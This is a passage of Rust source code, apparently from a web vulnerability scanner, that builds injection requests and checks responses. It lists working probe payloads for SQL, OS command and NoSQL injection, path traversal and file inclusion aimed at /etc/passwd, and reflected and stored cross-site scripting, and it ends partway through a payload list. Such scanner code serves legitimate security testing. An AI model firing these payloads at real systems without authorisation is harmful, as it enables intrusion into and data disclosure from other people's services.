//! Active analysis: inject test payloads and infer a vulnerability from the response difference.
//!
//! Every check follows the same shape: send a baseline, send a payload, compare. What counts as
//! evidence is per check — a reflected marker, a changed status, a changed length, or a delay — and
//! nothing is reported without one.

use super::{Finding, Severity};
use crate::scanner::http::Response;
use crate::scanner::profile::{Strength, Tier};

/// What one probe concluded.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Signal {
    /// Nothing distinguishable from the baseline.
    Nothing,
    /// The payload came back verbatim.
    Reflected,
    /// The body carries a database error.
    Error,
    /// The body carries a rendered artefact of the payload.
    Evaluated,
    /// The response took noticeably longer.
    Delayed,
    /// The payload came back percent-encoded, so it would not execute as-is.
    Inert,
}

impl Signal {
    /// Inert reflections are worth recording but are not proof of a vulnerability.
    pub fn is_interesting(self) -> bool {
        !matches!(self, Signal::Nothing)
    }

    pub fn is_exploitable(self) -> bool {
        !matches!(self, Signal::Nothing | Signal::Inert)
    }
}

/// How two responses differ.
#[derive(Clone, Debug)]
pub struct Difference {
    pub status_changed: bool,
    pub length_changed: bool,
    pub baseline_length: usize,
    pub payload_length: usize,
}

impl Difference {
    /// Responses of very different sizes are the strongest signal of a behaviour change.
    pub fn length_delta(&self) -> usize {
        self.payload_length.abs_diff(self.baseline_length)
    }
}

/// The parameters a page offers to the scanner.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct InjectionPoint {
    /// The URL to request.
    pub url: String,
    /// Parameter name.
    pub name: String,
    /// How the value travels.
    pub method: InjectionMethod,
    /// The other fields, when this is a form post; for a `JsonField`, the object's other
    /// properties as (name, raw JSON value), sent back verbatim in this order.
    pub siblings: Vec<(String, String)>,
    /// Where a `JsonField`'s own property goes among `siblings` when the body is rebuilt: 0 is
    /// first, `siblings.len()` (or more) is last. Other methods ignore it.
    pub position: usize,
    /// The verb a `Form` or `JsonField` body is sent with (`None` means `POST`), or a `Query`
    /// point's verb (`None` means `GET`). Set from a captured request so a `PUT` API is probed
    /// with `PUT`. Other methods ignore it.
    pub http_method: Option<String>,
    /// A `Query` point's request body, sent unchanged with `content_type`: the body of the
    /// captured non-`GET` request it came from. Other methods ignore it.
    pub body: Option<String>,
    /// The `Content-Type` sent with `body`.
    pub content_type: Option<String>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum InjectionMethod {
    Query,
    /// A POST field whose value gets replaced (`application/x-www-form-urlencoded`).
    Form,
    /// The value is placed in the path, between two markers.
    Path,
    /// A JSON object property (`application/json`, JSON-escaped per `auditing.html#encoding-data-within-insertion-points`).
    JsonField,
    /// An HTTP Cookie (`Cookie: name=value`).
    Cookie,
    /// An HTTP request header (`Referer`, `X-Forwarded-For`, `Origin`, `User-Agent`).
    Header,
}

/// Returns `true` when `name` matches Gulp's `ignored_insertion_points` list from
/// `resources/Preferences/AuditDefaults.json` (`_ga`, `_gid`, `_gat`, `AWSALB*`, `JSESSIONID`,
/// `PHPSESSID`, `ASP.NET_SessionId`, `__VIEWSTATE`, `__EVENTVALIDATION`, etc.).
pub fn is_ignored_insertion_point(name: &str) -> bool {
    let lower = name.trim().to_ascii_lowercase();
    matches!(
        lower.as_str(),
        "_ga"
            | "_gid"
            | "_gat"
            | "jsessionid"
            | "phpsessid"
            | "asp.net_sessionid"
            | "cfid"
            | "cftoken"
            | "session_id"
            | "__viewstate"
            | "__eventvalidation"
            | "__eventtarget"
            | "__eventargument"
            | "version"
            | "encoding"
            | "standalone"
            | "xml:lang"
    ) || lower.starts_with("_ga_")
        || lower.starts_with("_gac_")
        || lower.starts_with("awsalb")
        || lower.starts_with("aspsessionid")
        || lower.starts_with("xmlns")
}

/// Computes Gulp Scanner's 80/20 Audit Prioritization Score (`auditing.html#audit-prioritization`):
/// - 80% weight: Attack surface exposure (`unique_insertion_points * 16`, up to 80)
/// - 20% weight: Interest level (state-changing method POST/PUT/PATCH/DELETE +8,
///   structured content JSON/XML/HTML +6, authenticated +6).
pub fn priority_score(
    method: &str,
    content_type: &str,
    unique_insertion_points: usize,
    authenticated: bool,
) -> u32 {
    let exposure = ((unique_insertion_points as u32) * 16).min(80);
    let method_score = if matches!(
        method.to_ascii_uppercase().as_str(),
        "POST" | "PUT" | "PATCH" | "DELETE"
    ) {
        8
    } else {
        2
    };
    let ct_lower = content_type.to_ascii_lowercase();
    let content_score = if ct_lower.contains("json")
        || ct_lower.contains("xml")
        || ct_lower.contains("html")
    {
        6
    } else {
        1
    };
    let auth_score = if authenticated { 6 } else { 0 };
    exposure + method_score + content_score + auth_score
}

impl InjectionPoint {
    pub fn query(url: &str, name: &str) -> Self {
        InjectionPoint {
            url: url.to_string(),
            name: name.to_string(),
            method: InjectionMethod::Query,
            siblings: Vec::new(),
            position: 0,
            http_method: None,
            body: None,
            content_type: None,
        }
    }

    pub fn json_field(url: &str, name: &str) -> Self {
        InjectionPoint {
            url: url.to_string(),
            name: name.to_string(),
            method: InjectionMethod::JsonField,
            siblings: Vec::new(),
            position: 0,
            http_method: None,
            body: None,
            content_type: None,
        }
    }

    pub fn header(url: &str, header_name: &str) -> Self {
        InjectionPoint {
            url: url.to_string(),
            name: header_name.to_string(),
            method: InjectionMethod::Header,
            siblings: Vec::new(),
            position: 0,
            http_method: None,
            body: None,
            content_type: None,
        }
    }

    pub fn cookie(url: &str, cookie_name: &str) -> Self {
        InjectionPoint {
            url: url.to_string(),
            name: cookie_name.to_string(),
            method: InjectionMethod::Cookie,
            siblings: Vec::new(),
            position: 0,
            http_method: None,
            body: None,
            content_type: None,
        }
    }

    /// Builds an unmodified baseline GET request for `url` without injecting synthetic parameters.
    pub fn baseline_request(url: &str) -> Option<(String, u16, bool, String)> {
        let (host, port, tls) = super::endpoint(url)?;
        let target = super::http::path_of(url);
        let raw = format!(
            "GET {target} HTTP/1.1\r\nHost: {}\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nConnection: close\r\n\r\n",
            host_header(&host, port, tls)
        );
        Some((host, port, tls, raw))
    }

    /// The verb for a `Form` or `JsonField` body: `http_method` when it is a plain token,
    /// otherwise `POST`.
    fn body_verb(&self) -> &str {
        self.verb_or("POST")
    }

    /// `http_method` when it is a plain token, otherwise `default`.
    fn verb_or<'a>(&'a self, default: &'a str) -> &'a str {
        match self.http_method.as_deref() {
            Some(verb) if !verb.is_empty() && verb.bytes().all(|b| b.is_ascii_alphabetic()) => verb,
            _ => default,
        }
    }

    /// The request to send with `value` substituted, as (host, port, tls, raw).
    pub fn request(&self, value: &str) -> Option<(String, u16, bool, String)> {
        let (host, port, tls) = super::endpoint(&self.url)?;
        let raw = match self.method {
            InjectionMethod::Query => {
                let base = super::http::path_of(&self.url);
                let encoded_pair = format!(
                    "{}={}",
                    super::http::encode(&self.name),
                    super::http::encode(value)
                );
                let target = if let Some((path_only, query_str)) = base.split_once('?') {
                    let mut replaced = false;
                    let mut pairs: Vec<String> = query_str
                        .split('&')
                        .filter(|s| !s.is_empty())
                        .map(|pair| {
                            let k = pair.split('=').next().unwrap_or(pair);
                            if k == self.name || super::http::encode(&self.name) == k {
                                replaced = true;
                                encoded_pair.clone()
                            } else {
                                pair.to_string()
                            }
                        })
                        .collect();
                    if !replaced {
                        pairs.push(encoded_pair);
                    }
                    format!("{path_only}?{}", pairs.join("&"))
                } else {
                    format!("{base}?{encoded_pair}")
                };
                // A captured non-GET request keeps its verb and its body; only the query changes.
                let mut extra = String::new();
                if let Some(content_type) = self.content_type.as_deref() {
                    let content_type = content_type.replace(['\r', '\n'], "");
                    extra.push_str(&format!("Content-Type: {content_type}\r\n"));
                }
                let body = self.body.as_deref().unwrap_or_default();
                if self.body.is_some() {
                    extra.push_str(&format!("Content-Length: {}\r\n", body.len()));
                }
                format!(
                    "{} {target} HTTP/1.1\r\nHost: {}\r\n{extra}Connection: close\r\n\r\n{body}",
                    self.verb_or("GET"),
                    host_header(&host, port, tls)
                )
            }
            InjectionMethod::Form => {
                let mut fields = self.siblings.clone();
                fields.push((self.name.clone(), value.to_string()));
                let post = super::http::build_post(&self.url, &host, port, tls, &fields);
                match self.body_verb() {
                    "POST" => post,
                    verb => format!("{verb}{}", &post["POST".len()..]),
                }
            }
            InjectionMethod::Path => {
                let base = super::http::path_of(&self.url);
                let target = base.replace("{value}", &super::http::encode(value));
                format!(
                    "GET {target} HTTP/1.1\r\nHost: {}\r\nConnection: close\r\n\r\n",
                    host_header(&host, port, tls)
                )
            }
            InjectionMethod::JsonField => {
                let target = super::http::path_of(&self.url);
                let mut members: Vec<String> = self
                    .siblings
                    .iter()
                    .map(|(name, raw)| format!("{}:{raw}", serde_json::Value::from(name.as_str())))
                    .collect();
                members.insert(
                    self.position.min(members.len()),
                    // Name and value are JSON strings, whatever characters they hold.
                    format!(
                        "{}:{}",
                        serde_json::Value::from(self.name.as_str()),
                        serde_json::Value::from(value)
                    ),
                );
                let body = format!("{{{}}}", members.join(","));
                format!(
                    "{} {target} HTTP/1.1\r\nHost: {}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    self.body_verb(),
                    host_header(&host, port, tls),
                    body.len()
                )
            }
            InjectionMethod::Cookie => {
                let target = super::http::path_of(&self.url);
                format!(
                    "GET {target} HTTP/1.1\r\nHost: {}\r\nCookie: {}={}\r\nConnection: close\r\n\r\n",
                    host_header(&host, port, tls),
                    self.name,
                    super::http::encode(value)
                )
            }
            InjectionMethod::Header => {
                let target = super::http::path_of(&self.url);
                let safe_val = value.replace(['\r', '\n'], "");
                format!(
                    "GET {target} HTTP/1.1\r\nHost: {}\r\n{}: {safe_val}\r\nConnection: close\r\n\r\n",
                    host_header(&host, port, tls),
                    self.name
                )
            }
        };
        Some((host, port, tls, raw))
    }
}

fn host_header(host: &str, port: u16, tls: bool) -> String {
    let default = if tls { 443 } else { 80 };
    if port == default {
        host.to_string()
    } else {
        format!("{host}:{port}")
    }
}

/// Payloads grouped by the strength at which they start to apply.
#[derive(Clone, Copy, Debug)]
pub struct Payloads {
    pub low: &'static [&'static str],
    pub medium: &'static [&'static str],
    pub high: &'static [&'static str],
    pub insane: &'static [&'static str],
}

impl Payloads {
    /// Cumulative payloads for `s`: Low is `low`, Medium adds `medium`, and so on.
    pub fn up_to(&self, s: Strength) -> Vec<&'static str> {
        let mut out: Vec<&'static str> = self.low.to_vec();
        if s >= Strength::Medium {
            out.extend_from_slice(self.medium);
        }
        if s >= Strength::High {
            out.extend_from_slice(self.high);
        }
        if s >= Strength::Insane {
            out.extend_from_slice(self.insane);
        }
        out
    }

    /// Every payload regardless of strength.
    pub fn all(&self) -> Vec<&'static str> {
        self.up_to(Strength::Insane)
    }
}

/// How a rule decides a response shows the vulnerability.
#[derive(Clone, Copy, Debug)]
pub enum Detection {
    /// Inspect a single response.
    Signal(fn(&Response, &str) -> Signal),
    /// Compare response time against a baseline (not yet implemented).
    TimeDelay { build: fn(u32) -> Vec<String> },
    /// Compare a true/false payload pair (not yet implemented).
    BooleanPair { pairs: &'static [(&'static str, &'static str)] },
    /// Persistent (stored) injection: inject a unique marker at every insertion point during the
    /// audit, recording each in the shared marker log, then hunt for the markers in a re-fetch of
    /// every crawled page after the audit. `build` embeds a marker token into the sent payload.
    Marker { build: fn(&str) -> String },
}

/// A single named check.
#[derive(Clone, Debug)]
pub struct Check {
    /// Stable dotted identifier, e.g. `sqli.error`.
    pub id: &'static str,
    pub name: &'static str,
    pub severity: Severity,
    /// Lowest scan tier that runs this rule.
    pub min_tier: Tier,
    /// What to inject, grouped by strength.
    pub payloads: Payloads,
    /// How the rule decides a response shows the vulnerability.
    pub detection: Detection,
    /// Explains why the signal is a finding.
    pub explain: &'static str,
}

/// Whether the payload came back, and how strongly.
///
/// A payload echoed verbatim lands in the response as executable markup; the same payload echoed
/// only in its percent-encoded form is much weaker evidence, because it will not execute as-is.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Reflection {
    None,
    Encoded,
    Verbatim,
}

fn reflection(body: &str, payload: &str) -> Reflection {
    if payload.is_empty() {
        return Reflection::None;
    }
    if body.contains(payload) {
        return Reflection::Verbatim;
    }
    if body.contains(&super::http::encode(payload)) {
        return Reflection::Encoded;
    }
    Reflection::None
}

/// The body carries a recognisable database error.
fn database_error(body: &str) -> bool {
    const SIGNATURES: [&str; 16] = [
        "sql syntax",
        "mysql_fetch",
        "mysqli_",
        "postgresql query failed",
        "psqlexception",
        "syntax error at or near",
        "pg_query",
        "sqlite3::",
        "sqlite_error",
        "unrecognized token:",
        "ora-00933",
        "ora-01756",
        "odbc sql",
        "unclosed quotation mark",
        "warning: mysql",
        "microsoft ole db provider for sql server",
    ];
    let lower = body.to_ascii_lowercase();
    SIGNATURES.iter().any(|s| lower.contains(s))
}

/// Names the database engine behind a SQL error body, splitting the [`database_error`] signature
/// list per engine. Returns `"MySQL"`, `"PostgreSQL"`, `"MSSQL"`, `"Oracle"` or `"SQLite"` when a
/// fingerprint that is specific to one engine is present, or `None` for a generic syntax error that
/// names no engine (so the finding stays the plain "SQL injection"). The engines are checked in a
/// fixed order and the first match wins.
pub fn sql_error_database(body: &str) -> Option<&'static str> {
    let lower = body.to_ascii_lowercase();
    // Each engine's fingerprints are drawn from the combined `database_error` signature list, split
    // out so only engine-specific tokens classify (a bare "sql syntax" stays unnamed). The
    // signatures are chosen to be mutually exclusive rather than order-lucky: MSSQL uses
    // "microsoft sql server" (not a bare "sql server", which "mysql server" contains), and Oracle
    // uses `ora-` followed by a digit via `oracle_error_code` (so "flora-" does not match).
    const BY_ENGINE: [(&str, &[&str]); 5] = [
        ("MySQL", &["mysql", "mysqli_", "mysql_fetch", "mariadb"]),
        (
            "PostgreSQL",
            &["postgresql", "psqlexception", "pg_query", "pg_sleep", "syntax error at or near"],
        ),
        (
            "MSSQL",
            &[
                "microsoft ole db provider for sql server",
                "microsoft sql server",
                "odbc sql server",
                "unclosed quotation mark after the character string",
                "incorrect syntax near",
            ],
        ),
        (
            "Oracle",
            &["quoted string not properly terminated", "pls-", "oracle error"],
        ),
        ("SQLite", &["sqlite3::", "sqlite_error", "unrecognized token:"]),
    ];
    if let Some((name, _)) = BY_ENGINE
        .iter()
        .find(|(_, sigs)| sigs.iter().any(|s| lower.contains(s)))
    {
        return Some(name);
    }
    // Oracle `ORA-NNNNN` codes: `ora-` must be followed by a digit, so ordinary words ending in
    // "ora-" (e.g. "flora-") are not misread as Oracle errors.
    if oracle_error_code(&lower) {
        return Some("Oracle");
    }
    None
}

/// True when `lower` contains an `ora-` immediately followed by an ASCII digit (an Oracle error
/// code such as `ora-00933`), as opposed to an incidental `ora-` inside another word.
fn oracle_error_code(lower: &str) -> bool {
    let bytes = lower.as_bytes();
    lower.match_indices("ora-").any(|(idx, _)| {
        bytes
            .get(idx + 4)
            .is_some_and(|c| c.is_ascii_digit())
    })
}

/// The body shows a server-side template expression being evaluated.
fn template_evaluated(body: &str, payload: &str) -> bool {
    // The classic signal is that `{{7*7}}` came back as `49`: the braces are gone because the
    // engine ran the expression. Requiring braces to survive would miss the actual tell.
    if body.contains(payload) {
        return false;
    }
    if payload.contains("'7'") && body.contains("7777777") {
        return true;
    }
    let digits: String = payload
        .chars()
        .skip_while(|c| !c.is_ascii_digit())
        .take_while(|c| c.is_ascii_digit() || *c == '*' || *c == ' ')
        .collect();
    let mut expected = 1i64;
    for token in digits.split('*') {
        let token = token.trim();
        if let Ok(value) = token.parse::<i64>() {
            expected = expected.saturating_mul(value);
        }
    }
    let exp_str = expected.to_string();
    let has_standalone_expected = expected != 1
        && body.match_indices(&exp_str).any(|(idx, _)| {
            let prev = body[..idx].chars().next_back();
            let next = body[idx + exp_str.len()..].chars().next();
            !prev.is_some_and(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | ':'))
                && !next.is_some_and(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | ':'))
        });
    has_standalone_expected || body.to_ascii_lowercase().contains("template syntax")
}

/// The body shows a command being run.
fn command_output(body: &str) -> bool {
    const SIGNATURES: [&str; 4] = [
        "uid=0(root)",
        "uid=33(www-data)",
        "root:x:0:0",
        "www-data:x:",
    ];
    let lower = body.to_ascii_lowercase();
    SIGNATURES.iter().any(|s| lower.contains(s))
        || (lower.contains("uid=") && lower.contains("gid=") && lower.contains("groups="))
}

/// The body leaks a file that should not be readable.
fn file_disclosure(body: &str) -> bool {
    body.contains("root:x:0:0")
        || body.contains("[boot loader]")
        || body.contains("[extensions]")
        || (body.contains("<?php") && body.contains("?>") && body.contains("require"))
}

/// Jaccard similarity of two response bodies' line multisets, with every
/// occurrence of `payload` (raw and URL-encoded) removed first so that an
/// echoed payload does not count as a difference. 1.0 means identical,
/// 0.0 disjoint; two empty bodies score 1.0. Always finite.
pub fn body_similarity(a: &str, b: &str, payload: &str) -> f64 {
    use std::collections::HashMap;

    fn line_counts(body: &str, payload: &str, encoded: &str) -> HashMap<String, usize> {
        let mut text = body.to_string();
        if !payload.is_empty() {
            text = text.replace(payload, "");
        }
        if !encoded.is_empty() {
            text = text.replace(encoded, "");
        }
        let mut counts = HashMap::new();
        for line in text.lines() {
            // Blank and whitespace-only lines carry no signal; payload removal
            // can leave them behind, so they are dropped before counting.
            if line.trim().is_empty() {
                continue;
            }
            *counts.entry(line.to_string()).or_insert(0usize) += 1;
        }
        counts
    }

    let encoded = super::http::encode(payload);
    let ca = line_counts(a, payload, &encoded);
    let cb = line_counts(b, payload, &encoded);

    let mut intersection = 0usize;
    let mut union = 0usize;
    for (line, &na) in &ca {
        let nb = cb.get(line).copied().unwrap_or(0);
        intersection += na.min(nb);
        union += na.max(nb);
    }
    for (line, &nb) in &cb {
        if !ca.contains_key(line) {
            union += nb;
        }
    }

    if union == 0 {
        1.0
    } else {
        intersection as f64 / union as f64
    }
}

/// Confirms a time-based injection with a fast/slow/fast/slow pattern that a merely slow or noisy
/// server cannot fake.
///
/// `send(n)` sends a payload asking the target to delay `n` seconds and returns the elapsed
/// milliseconds, or `None` when the request failed. All three of the following must hold, in order:
///
/// 1. `send(5)`: elapsed ≥ `baseline_ms + 4500` — the long delay actually took effect.
/// 2. `send(0)`: elapsed < `baseline_ms + 2000` — asking for no delay is fast again, so the server
///    is not uniformly slow (this is what rejects a randomly/always-slow target).
/// 3. `send(5)` again: elapsed ≥ `baseline_ms + 4500` — the delay reproduces, not a one-off spike.
///
/// Any failed request (`None`) or any step that does not hold means "not confirmed".
pub async fn confirm_time_delay<F, Fut>(baseline_ms: u64, send: F) -> bool
where
    F: Fn(u32) -> Fut,
    Fut: std::future::Future<Output = Option<u64>>,
{
    let slow_threshold = baseline_ms.saturating_add(4_500);
    let fast_threshold = baseline_ms.saturating_add(2_000);

    // Step 1: a 5-second delay must slow the response down.
    let Some(first_slow) = send(5).await else {
        return false;
    };
    if first_slow < slow_threshold {
        return false;
    }
    // Step 2: asking for no delay must be fast again — a server that is always slow fails here.
    let Some(fast) = send(0).await else {
        return false;
    };
    if fast >= fast_threshold {
        return false;
    }
    // Step 3: the delay must reproduce, so a single timing spike is not reported.
    let Some(second_slow) = send(5).await else {
        return false;
    };
    second_slow >= slow_threshold
}

/// Confirms a boolean injection by comparing a true-condition response and a false-condition
/// response against the baseline, rejecting pages that simply change on every request.
///
/// `send_true`/`send_false` each return the response body for their condition, or `None` when the
/// request failed. The finding is confirmed only when all three hold:
///
/// 1. the true-condition body is ≥ 0.95 similar to `baseline_body` (an always-true condition does
///    not change the page), measured with [`body_similarity`] so an echoed `payload` is ignored;
/// 2. the false-condition body is < 0.90 similar (an always-false condition does change it);
/// 3. a repeated true-condition body is again ≥ 0.95 similar — a dynamic page that differs on every
///    request cannot satisfy this, so it is rejected.
///
/// Any failed request (`None`) at any of the three steps means "not confirmed": a transiently
/// failed false-condition request would otherwise return an empty body that looks maximally
/// different and falsely satisfy step 2.
pub async fn confirm_boolean<FT, FutT, FF, FutF>(
    baseline_body: &str,
    payload: &str,
    send_true: FT,
    send_false: FF,
) -> bool
where
    FT: Fn() -> FutT,
    FutT: std::future::Future<Output = Option<String>>,
    FF: Fn() -> FutF,
    FutF: std::future::Future<Output = Option<String>>,
{
    let Some(true_body) = send_true().await else {
        return false;
    };
    if body_similarity(baseline_body, &true_body, payload) < 0.95 {
        return false;
    }
    let Some(false_body) = send_false().await else {
        return false;
    };
    if body_similarity(baseline_body, &false_body, payload) >= 0.90 {
        return false;
    }
    // Re-request the true condition: a page that is simply dynamic will not reproduce the match.
    let Some(repeat_true) = send_true().await else {
        return false;
    };
    body_similarity(baseline_body, &repeat_true, payload) >= 0.95
}

/// One persistent-XSS marker that was injected during the audit, to be hunted for later.
#[derive(Clone, Debug)]
pub struct StoredMarker {
    /// The unique token embedded in the payload: distinguishes this injection from every other.
    pub token: String,
    /// The address the payload was submitted to.
    pub url: String,
    /// The insertion point (parameter / header / cookie name) it went into.
    pub parameter: String,
    /// The full payload sent, kept as finding evidence.
    pub payload: String,
    /// The *active* (executable) substring to hunt for: the payload minus any leading breakout, so
    /// a page that stored the value HTML-escaped or percent-encoded does not match (the markup would
    /// not appear verbatim). Matching this rather than the bare token is what keeps safely-escaped
    /// storage from being reported as a stored-XSS finding.
    pub active: String,
}

/// The active (executable) form of a marker payload: the payload with a leading `">` attribute
/// breakout stripped, leaving the markup (`<svg/onload=alert('token')>`) that must appear verbatim
/// in a page for the payload to execute there. If the stored value was escaped or encoded, this
/// substring will not be present.
pub fn active_marker_form(payload: &str) -> &str {
    payload.strip_prefix("\">").unwrap_or(payload)
}

/// A shared log of injected markers, written by the aggregator and read by the re-fetch pass.
pub type MarkerLog = std::sync::Arc<std::sync::Mutex<Vec<StoredMarker>>>;

/// A fresh, process-unique marker token. No RNG dependency: a monotonic counter plus the current
/// nanosecond clock makes a token that will not appear naturally in a page or collide across
/// injections. The `gsx` prefix keeps it searchable and recognisable in evidence.
pub fn new_marker_token() -> String {
    use std::sync::atomic::{AtomicU64, Ordering};
    static COUNTER: AtomicU64 = AtomicU64::new(0);
    let n = COUNTER.fetch_add(1, Ordering::Relaxed);
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    format!("gsx{nanos:x}{n:x}")
}

/// Wraps a marker token in a stored-XSS probe payload: an element that would execute if the token
/// surfaces unescaped. The token is what the re-fetch searches for. Non-destructive.
pub fn persistent_marker_payload(token: &str) -> String {
    format!("\"><svg/onload=alert('{token}')>")
}

/// The recorded markers whose *active* payload form appears verbatim in `body`: the surfaced
/// (executable) stored-XSS markers for a page. A marker that was stored HTML-escaped or
/// percent-encoded does not match, so safe storage is never reported. The single search routine the
/// re-fetch pass and its unit test share.
pub fn markers_found_in<'a>(body: &str, markers: &'a [StoredMarker]) -> Vec<&'a StoredMarker> {
    markers
        .iter()
        .filter(|m| !m.active.is_empty() && body.contains(&m.active))
        .collect()
}

/// Builds the SQL time-based payloads for a `n`-second delay, one per database family. A delay of
/// `n = 0` yields the instant form of each (so the confirmation's fast step is honest). No
/// destructive statements are used.
/// The templates are ordered so the cheapest, most common sleep (MySQL) comes first and the
/// aggregator can run a strength-limited prefix of them. SQLite is intentionally absent: it has no
/// `sleep()`, and the only time-based form is a hardware-dependent heavy query that risks the
/// scanned host's stability — SQLite stays covered by error-based detection instead.
fn sqli_time_payloads(n: u32) -> Vec<String> {
    vec![
        format!("1' AND SLEEP({n})-- -"),                       // MySQL / MariaDB
        format!("1'||pg_sleep({n})--"),                         // PostgreSQL
        format!("1'; WAITFOR DELAY '0:0:{n}'--"),               // Microsoft SQL Server
        format!("1\" AND SLEEP({n})-- -"),                      // MySQL, double-quoted context
        format!("1' AND 1=(SELECT 1 FROM PG_SLEEP({n}))-- -"),  // PostgreSQL, subquery form
    ]
}

/// Builds the OS-command time-based payloads for a `n`-second delay. `sleep` on POSIX shells and
/// `ping -n` on Windows (one extra echo ≈ one second). No destructive commands are used.
fn cmdi_time_payloads(n: u32) -> Vec<String> {
    vec![
        format!("; sleep {n}"),
        format!("| sleep {n}"),
        format!("|| sleep {n}"),
        format!("& sleep {n}"),
        format!("`sleep {n}`"),
        format!("$(sleep {n})"),
        format!("& ping -n {} 127.0.0.1 &", n + 1), // Windows
        format!("| ping -n {} 127.0.0.1", n + 1),
    ]
}

/// Builds the MongoDB `$where` time-based payloads for a `n`-second delay. `$where` runs
/// server-side JavaScript, so a `sleep(ms)` busy-wait delays the query by the requested time. The
/// milliseconds form (`n * 1000`) and the two breakout shapes cover value and JSON contexts. No
/// destructive operation is used.
fn nosqli_time_payloads(n: u32) -> Vec<String> {
    let ms = n * 1_000;
    vec![
        format!("{{\"$where\":\"sleep({ms})\"}}"),
        format!("';sleep({ms});'"),
        format!("0;return sleep({ms})"),
    ]
}

/// SQL injection confirmed by a true/false boolean pair: an always-true condition leaves the page
/// unchanged, an always-false condition changes it, and the true page reproduces.
pub fn sql_injection_boolean() -> Check {
    Check {
        id: "sqli.boolean",
        name: "SQL injection (boolean)",
        severity: Severity::High,
        min_tier: Tier::Fast,
        payloads: Payloads {
            low: &["' AND '1'='1", "' AND '1'='2"],
            medium: &["1 AND 1=1", "1 AND 1=2"],
            high: &["' AND '1'='1'-- -", "' AND '1'='2'-- -"],
            insane: &["\" AND \"1\"=\"1", "\" AND \"1\"=\"2"],
        },
        detection: Detection::BooleanPair {
            pairs: &[
                ("' AND '1'='1", "' AND '1'='2"),
                ("1 AND 1=1", "1 AND 1=2"),
                ("' AND '1'='1'-- -", "' AND '1'='2'-- -"),
                ("\" AND \"1\"=\"1", "\" AND \"1\"=\"2"),
            ],
        },
        explain: "An always-true condition left the page unchanged while an always-false one changed it, proving the value reaches the SQL query.",
    }
}

/// SQL injection confirmed by a reproducible time delay, named per database family.
pub fn sql_injection_time() -> Check {
    Check {
        id: "sqli.time",
        name: "SQL injection (time-based)",
        severity: Severity::High,
        min_tier: Tier::Balanced,
        payloads: Payloads {
            low: &["1' AND SLEEP(5)-- -"],
            medium: &["1'||pg_sleep(5)--"],
            high: &["1'; WAITFOR DELAY '0:0:5'--"],
            insane: &["1\" AND SLEEP(5)-- -", "1' AND 1=(SELECT 1 FROM PG_SLEEP(5))-- -"],
        },
        detection: Detection::TimeDelay { build: sqli_time_payloads },
        explain: "A sleep injected into the query delayed the response by the requested time, reproducibly, and only when a non-zero delay was asked for.",
    }
}

/// OS command injection confirmed by a reproducible time delay.
pub fn command_injection_time() -> Check {
    Check {
        id: "cmdi.time",
        name: "OS command injection (time-based)",
        severity: Severity::High,
        min_tier: Tier::Balanced,
        payloads: Payloads {
            low: &["; sleep 5"],
            medium: &["| sleep 5", "& sleep 5"],
            high: &["`sleep 5`", "$(sleep 5)"],
            insane: &["& ping -n 6 127.0.0.1 &"],
        },
        detection: Detection::TimeDelay { build: cmdi_time_payloads },
        explain: "A shell sleep injected into the command delayed the response by the requested time, reproducibly, and only when a non-zero delay was asked for.",
    }
}

/// Path traversal, one payload per encoding the filter might expect.
pub fn path_traversal() -> Check {
    Check {
        id: "path.traversal",
        name: "Path traversal",
        severity: Severity::High,
        min_tier: Tier::Lightweight,
        payloads: Payloads {
            low: &[
            "../../../../../../etc/passwd",
            "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
            "....//....//....//....//etc/passwd",
            "..%252f..%252f..%252f..%252fetc%252fpasswd",
        ],
            medium: &[],
            high: &[],
            insane: &[],
        },
        detection: Detection::Signal(|response, _| {
            if file_disclosure(&response.body) {
                Signal::Evaluated
            } else {
                Signal::Nothing
            }
        }),
        explain: "A file outside the web root came back with recognisable contents.",
    }
}

/// Local file inclusion via wrapper schemes.
pub fn local_file_inclusion() -> Check {
    Check {
        id: "lfi",
        name: "Local file inclusion",
        severity: Severity::High,
        min_tier: Tier::Lightweight,
        payloads: Payloads {
            low: &[
            "php://filter/convert.base64-encode/resource=index.php",
            "file:///etc/passwd",
            "/etc/passwd",
        ],
            medium: &[],
            high: &[],
            insane: &[],
        },
        detection: Detection::Signal(|response, _| {
            if file_disclosure(&response.body) {
                Signal::Evaluated
            } else {
                Signal::Nothing
            }
        }),
        explain: "A local file was included and its contents returned.",
    }
}

/// SQL injection, detected by error text or multi-token SQL payload reflection.
pub fn sql_injection() -> Check {
    Check {
        id: "sqli.error",
        name: "SQL injection",
        severity: Severity::High,
        min_tier: Tier::Lightweight,
        payloads: Payloads {
            low: &[
            "'",
            "\"",
            "' OR '1'='1",
            "' OR '1'='1' --",
            "1' AND (SELECT 1 FROM dual)--",
            "admin'--",
            "1; SELECT 1--",
        ],
            medium: &[],
            high: &[],
            insane: &[],
        },
        detection: Detection::Signal(|response, payload| {
            if database_error(&response.body) {
                Signal::Error
            } else if payload.len() >= 4 {
                match reflection(&response.body, payload) {
                    Reflection::Verbatim => Signal::Reflected,
                    Reflection::Encoded => Signal::Inert,
                    Reflection::None => Signal::Nothing,
                }
            } else {
                Signal::Nothing
            }
        }),
        explain: "The response carries a database error or echoes an injected SQL fragment.",
    }
}

/// Cross-site scripting by reflection.
pub fn cross_site_scripting() -> Check {
    Check {
        id: "xss.reflected",
        name: "Cross-site scripting (reflected)",
        severity: Severity::Medium,
        min_tier: Tier::Lightweight,
        // Context-aware payloads, grouped by strength: the plain element contexts first, then an
        // attribute breakout, then a `<script>`/JS-string breakout, then a URL (href/src) context.
        payloads: Payloads {
            low: &[
                "<script>alert(1)</script>",
                "\"><script>alert(1)</script>",
                "'><img src=x onerror=alert(1)>",
                "<svg/onload=alert(1)>",
            ],
            // Attribute context: break out of a double- or single-quoted attribute value.
            medium: &[
                "\" autofocus onfocus=alert(1) x=\"",
                "' autofocus onfocus=alert(1) x='",
